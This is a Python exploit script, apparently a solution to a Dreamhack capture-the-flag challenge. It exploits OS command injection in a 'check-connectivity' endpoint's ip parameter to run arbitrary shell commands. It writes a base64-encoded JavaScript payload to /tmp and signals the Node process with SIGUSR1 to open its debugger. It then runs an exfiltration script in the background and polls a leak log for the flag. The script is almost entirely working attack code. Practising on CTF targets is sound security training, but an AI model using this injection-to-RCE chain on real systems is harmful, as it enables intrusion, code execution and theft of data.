import requests
import base64
import re
import time

url = 'http://host3.dreamhack.games:11939/'
s = requests.Session()

def rce(cmd):
    res = s.get(f'{url}/check-connectivity', params={
        'ip': f'1.1.1.1; {cmd}'
    })

    return res.json()['result']

# upload payload script
with open('payload.js', 'r') as f:
    payload = f.read()

b64 = base64.b64encode(payload.encode()).decode()
rce(f'echo {b64} | base64 -d > /tmp/payload.js')

# find node pid
resp = rce("ps aux | grep '[n]ode index.js'")

pid = re.findall(r'([0-9]+) root', resp)[0].strip()

print("> Node PID:", pid)

# start websocket server
rce(f'kill -USR1 {pid}')

print("> Started websocket server")

# run payload script in background
rce("nohup node /tmp/payload.js </dev/null >/tmp/payload.out 2>&1 & true")

print("> Started exfil script")

# poll exfil log
while True:
    print("> Checking capture log...")
    out = rce("cat /tmp/leak.log 2>/dev/null")

    if 'DH{' in out:
        flag = re.findall(r'(DH{.+?})', out)[0].strip()

        print("Flag:", flag)
        break

    time.sleep(5)